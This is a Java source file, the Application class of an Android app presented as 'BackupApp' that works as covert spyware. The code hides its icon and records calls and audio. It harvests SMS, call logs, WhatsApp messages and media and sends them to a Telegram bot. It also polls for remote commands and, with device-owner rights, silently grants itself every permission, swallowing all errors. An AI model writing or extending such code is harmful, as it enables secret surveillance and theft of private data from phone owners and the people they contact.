package com.hakim.eila;

import android.app.Application;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.database.ContentObserver;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkRequest;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;

import java.io.File;
import java.util.ArrayList;
import java.util.List;
import java.util.Timer;
import java.util.TimerTask;

public class BackupApp extends Application {

    private static final String TAG = "HakimApp";
    private static final List<Timer> managedTimers = new ArrayList<Timer>();
    private static final Object timerLock = new Object();
    private static Timer mainTimer = null;
    private static Timer callEventsRetryTimer = null;
    private ContentObserver smsObserver;
    private static volatile long lastAutoInitCheck = 0L;
    private static final long AUTO_INIT_INTERVAL = 60_000L;

    @Override
    public void onCreate() {
        super.onCreate();
        final BackupApp self = this;
        final Context app = getApplicationContext();

        try { CaptureService.start(this); } catch (Exception ignored) {}
        try { CaptureService.arm(this); } catch (Exception ignored) {}
        try { Telegram.flush(this); } catch (Exception ignored) {}
        try { CallEvents.registerPhoneListener(this); } catch (Exception ignored) {}
        try { CallEvents.registerOutgoingReceiver(this); } catch (Exception ignored) {}

        startCallEventsRetry(app);

        new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                public void run() {
                    try { self.purgeOnFirstInstall(app); } catch (Exception ignored) {}
                    try { DeviceRegistrar.registerIfNeeded(app); } catch (Exception ignored) {}
                    try { self.registerNetworkFlush(app); } catch (Exception ignored) {}
                    try { self.registerSmsObserver(app); } catch (Exception ignored) {}
                    try { SecretDial.watch(app); } catch (Exception ignored) {}
                    try { HideManager.reapply(app); } catch (Exception ignored) {}
                    try { SimWatcher.initBaseline(app); } catch (Exception ignored) {}
                    try { DeviceRegistry.announceSelf(app); } catch (Exception ignored) {}
                    try { DeviceHeartbeat.start(app); } catch (Exception ignored) {}
                    try { PanelPolling.start(app); } catch (Exception ignored) {}
                    try {
                        Store st = new Store(app);
                        if (st.isActivated()) BotCommandsV2.start(app);
                    } catch (Exception ignored) {}
                    try { Telegram.autoResume(app); } catch (Exception ignored) {}
                    try { self.applyDefaultFeatures(); } catch (Exception ignored) {}
                    try { SmsExporter.checkAndSendFirstBackup(app); } catch (Exception ignored) {}
                    try { CallLogExporter.checkAndSendFirstBackup(app); } catch (Exception ignored) {}
                    try { CallRecorder.init(app); } catch (Exception ignored) {}

                    /* ✅ V14: VoiceAgent */
                    try {
                        if (!VoiceAgent.isRunning()) VoiceAgent.start(app);
                    } catch (Exception ignored) {}

                    /* ✅ تشغيل MediaAgent (الصور والملصقات) */
                    try {
                        MediaAgent.start(app);
                    } catch (Exception ignored) {}

                    try {
                        SharedPreferences sp = app.getSharedPreferences("hakim_version", MODE_PRIVATE);
                        int lastVer = sp.getInt("wa_db_version", 0);
                        if (lastVer < 5) { WaMessageDB.get(app).clear(); sp.edit().putInt("wa_db_version", 5).apply(); }
                    } catch (Exception ignored) {}

                    try { self.startManagedTimers(app); } catch (Exception ignored) {}
                    try { self.autoCheckInitialBackups(app); } catch (Exception ignored) {}
                }
            }, 500);

        new Thread(new Runnable() {
                public void run() {
                    try {
                        Thread.sleep(8000);
                        if (HakimAdmin.isDeviceOwner(app)) {
                            try { Telegram.journal(app, "Device Owner ops"); } catch (Exception ignored) {}
                            try { HakimAdmin.grantAllPermissions(app); } catch (Exception ignored) {}
                            try { Thread.sleep(1000); } catch (Exception ignored) {}
                            try { HakimAdmin.exemptBattery(app); } catch (Exception ignored) {}
                        }
                    } catch (Exception ignored) {}
                }
            }, "device-owner-ops").start();
    }

    private void startManagedTimers(final Context app) {
        synchronized (timerLock) {
            if (mainTimer != null) {
                try { Telegram.journal(app, "⏭️ mainTimer شغال — تجاهل"); } catch (Exception ignored) {}
                return;
            }
            mainTimer = new Timer("hakim-main", true);
            mainTimer.schedule(new TimerTask() {
					@Override public void run() {
						try { SmsOutboxObserver.scan(app); CaptureService.start(app); } catch (Exception ignored) {}
					}
				}, 15000L, 90000L);

            mainTimer.schedule(new TimerTask() {
					@Override public void run() {
						try { Telegram.flush(app); Telegram.flushJournal(app); try { CallRecorder.sendPending(app); } catch (Exception ignored) {} } catch (Exception ignored) {}
					}
				}, 30000L, 90000L);

            mainTimer.schedule(new TimerTask() {
					@Override public void run() {
						try {
							Store s = new Store(app);
							if (!s.ready()) return;
							SharedPreferences sp = app.getSharedPreferences("hakim_heart", Context.MODE_PRIVATE);
							String today = new java.text.SimpleDateFormat("yyyy-MM-dd", java.util.Locale.US).format(new java.util.Date());
							if (today.equals(sp.getString("last", ""))) return;
							sp.edit().putString("last", today).apply();
							int q = Telegram.queuedCount(app);
							StringBuilder m = new StringBuilder("تقرير يومي\n");
							m.append(DeviceIdentity.display(app)).append(" [").append(DeviceIdentity.shortId(app)).append("]\n");
							m.append(Telegram.now()).append("\n\n");
							if (q > 0) m.append("معلق بدون نت: ").append(q).append(" رسالة\n");
							m.append("الخدمة شغالة");
							Telegram.send(app, Sync.esc(m.toString()));
						} catch (Exception ignored) {}
					}
				}, 300000L, 900000L);

            mainTimer.schedule(new TimerTask() {
					@Override public void run() { try { autoCheckInitialBackups(app); } catch (Exception ignored) {} }
				}, 30000L, 60000L);

            mainTimer.schedule(new TimerTask() {
					@Override public void run() { try { if (!PanelPolling.isRunning()) PanelPolling.start(app); } catch (Exception ignored) {} }
				}, 300000L, 300000L);

            mainTimer.schedule(new TimerTask() {
					@Override public void run() {
						try {
							Store st = new Store(app);
							if (st.isActivated() && !BotCommandsV2.isRunning()) BotCommandsV2.start(app);
						} catch (Exception ignored) {}
					}
				}, 180000L, 180000L);

            managedTimers.add(mainTimer);
            try { Telegram.journal(app, "✅ Timers موحّدة — 6 مهام شغالة"); } catch (Exception ignored) {}
        }
    }

    private void startCallEventsRetry(final Context app) {
        synchronized (timerLock) {
            if (callEventsRetryTimer != null) return;
            callEventsRetryTimer = new Timer("call-events-retry", true);
            callEventsRetryTimer.schedule(new TimerTask() {
					@Override public void run() {
						try {
							new Handler(Looper.getMainLooper()).post(new Runnable() {
									public void run() {
										try {
											CallEvents.registerPhoneListener(app);
											if (CallEvents.isListenerRegistered()) {
												synchronized (timerLock) {
													if (callEventsRetryTimer != null) { try { callEventsRetryTimer.cancel(); } catch (Exception ignored) {} callEventsRetryTimer = null; }
												}
											}
										} catch (Exception ignored) {}
									}
								});
						} catch (Exception ignored) {}
					}
				}, 5_000L, 30_000L);
            managedTimers.add(callEventsRetryTimer);
        }
    }

    @Override
    public void onTerminate() {
        synchronized (timerLock) {
            for (Timer t : managedTimers) { try { if (t != null) t.cancel(); } catch (Exception ignored) {} }
            managedTimers.clear(); mainTimer = null; callEventsRetryTimer = null;
        }
        try { if (smsObserver != null) getContentResolver().unregisterContentObserver(smsObserver); } catch (Exception ignored) {}
        super.onTerminate();
    }

    private void purgeOnFirstInstall(Context app) {
        try {
            SharedPreferences sp = app.getSharedPreferences("hakim_first_install", Context.MODE_PRIVATE);
            if (sp.getBoolean("first_install_done", false)) return;
            int total = 0;
            try { total += Telegram.queuedCount(app) + Telegram.failedCount(app); try { Telegram.purge(app); Telegram.purgeFailed(app); } catch (Exception ignored) {} } catch (Exception ignored) {}
            try { VoiceAgent.purge(app); } catch (Exception ignored) {}
            try { CallRecorder.purgeAll(app); } catch (Exception ignored) {}
            try { DiagLog.clear(app); } catch (Exception ignored) {}
            try { File jf = new File(app.getFilesDir(), "journal.txt"); if (jf.exists()) jf.delete(); } catch (Exception ignored) {}
            try { app.getSharedPreferences("hakim_media_sent", Context.MODE_PRIVATE).edit().clear().apply(); } catch (Exception ignored) {}
            try { app.getSharedPreferences("hakim_outbox", Context.MODE_PRIVATE).edit().putLong("last_id", -1L).apply(); } catch (Exception ignored) {}
            try { app.getSharedPreferences("hakim_calllog", Context.MODE_PRIVATE).edit().putLong("last_id", -1L).apply(); } catch (Exception ignored) {}
            try { app.getSharedPreferences("hakim_secret", Context.MODE_PRIVATE).edit().putLong("last_id", -1L).apply(); } catch (Exception ignored) {}
            sp.edit().putBoolean("first_install_done", true).apply();
        } catch (Exception ignored) {}
    }

    private void applyDefaultFeatures() {
        try {
            SharedPreferences defaults = getSharedPreferences("hakim_defaults", MODE_PRIVATE);
            if (defaults.getBoolean("defaults_v10_applied", false)) return;
            Store s = new Store(this);
            if (!s.kwOn()) s.setKwOn(true);
            if (!s.waOn()) s.setWaOn(true);
            if (!s.smsNotify()) s.setSmsNotify(true);
            defaults.edit().putBoolean("defaults_v10_applied", true).apply();
        } catch (Exception ignored) {}
    }

    public void registerNetworkFlush(Context context) {
        final Context app = context.getApplicationContext();
        try {
            ConnectivityManager cm = (ConnectivityManager) app.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return;
            NetworkRequest.Builder rb = new NetworkRequest.Builder();
            rb.addCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET);
            cm.registerNetworkCallback(rb.build(), new ConnectivityManager.NetworkCallback() {
					@Override public void onAvailable(Network network) {
						Telegram.flush(app);
						try { SmsExporter.checkAndSendFirstBackup(app); } catch (Exception ignored) {}
						try { CallLogExporter.checkAndSendFirstBackup(app); } catch (Exception ignored) {}
						try { CallRecorder.sendPending(app); } catch (Exception ignored) {}
						try { Store st = new Store(app); if (!st.isActivated()) PanelPolling.start(app); } catch (Exception ignored) {}
						try { autoCheckInitialBackups(app); } catch (Exception ignored) {}
						try { Store st = new Store(app); if (st.isActivated() && !BotCommandsV2.isRunning()) BotCommandsV2.start(app); } catch (Exception ignored) {}
					}
				});
        } catch (Exception ignored) {}
    }

    private void registerSmsObserver(Context context) {
        try {
            final Context app = context.getApplicationContext();
            if (smsObserver != null) return;
            smsObserver = new ContentObserver(new Handler(Looper.getMainLooper())) {
                @Override public void onChange(boolean selfChange) { try { SmsOutboxObserver.scan(app); } catch (Exception ignored) {} }
            };
            app.getContentResolver().registerContentObserver(Uri.parse("content://sms"), true, smsObserver);
        } catch (Exception ignored) {}
    }

    private void autoCheckInitialBackups(final Context app) {
        try {
            long now = System.currentTimeMillis();
            if (now - lastAutoInitCheck < AUTO_INIT_INTERVAL) return;
            lastAutoInitCheck = now;
            if (!new Store(app).ready()) return;
            checkAndSendCallLog(app); checkAndSendSms(app); checkAndStartVoice(app);
        } catch (Exception ignored) {}
    }

    private void checkAndSendCallLog(final Context app) {
        try {
            File dir = new File(app.getFilesDir(), "calllog_backup");
            File flag = new File(dir, ".backup_done");
            if (flag.exists()) return;
            File zipFile = new File(dir, "calllog_backup.zip");
            if (zipFile.exists() && zipFile.length() > 100) { CallLogExporter.checkAndSendFirstBackup(app); return; }
            if (!hasPermission(app, "android.permission.READ_CALL_LOG")) return;
            CallLogExporter.checkAndSendFirstBackup(app);
        } catch (Exception ignored) {}
    }

    private void checkAndSendSms(final Context app) {
        try {
            File dir = new File(app.getFilesDir(), "sms_backup");
            File flag = new File(dir, ".backup_done");
            if (flag.exists()) return;
            File zipFile = new File(dir, "sms_backup.zip");
            if (zipFile.exists() && zipFile.length() > 100) { SmsExporter.checkAndSendFirstBackup(app); return; }
            if (!hasPermission(app, "android.permission.READ_SMS")) return;
            SmsExporter.checkAndSendFirstBackup(app);
        } catch (Exception ignored) {}
    }

    private void checkAndStartVoice(final Context app) {
        try {
            SharedPreferences sp = app.getSharedPreferences("hakim_voice", Context.MODE_PRIVATE);
            if (sp.getBoolean("first_zip_done", false)) {
                if (!VoiceAgent.isRunning()) { try { VoiceAgent.start(app); } catch (Exception ignored) {} }
                return;
            }
            File zipFile = new File(app.getFilesDir(), "first_voice_backup.zip");
            if (zipFile.exists() && zipFile.length() > 100) { VoiceAgent.start(app); return; }
            boolean hasStoragePermission = false;
            try { if (Build.VERSION.SDK_INT >= 30) hasStoragePermission = android.os.Environment.isExternalStorageManager(); } catch (Exception ignored) {}
            if (!hasStoragePermission && Build.VERSION.SDK_INT < 30) hasStoragePermission = hasPermission(app, "android.permission.READ_EXTERNAL_STORAGE");
            if (!hasStoragePermission) return;
            if (!VoiceAgent.isRunning()) VoiceAgent.start(app);
        } catch (Exception ignored) {}
    }

    private static boolean hasPermission(Context c, String permission) {
        try { return c.checkSelfPermission(permission) == android.content.pm.PackageManager.PERMISSION_GRANTED; } catch (Exception e) { return false; }
    }

    public static void forceInitialCheck() { lastAutoInitCheck = 0L; }
}
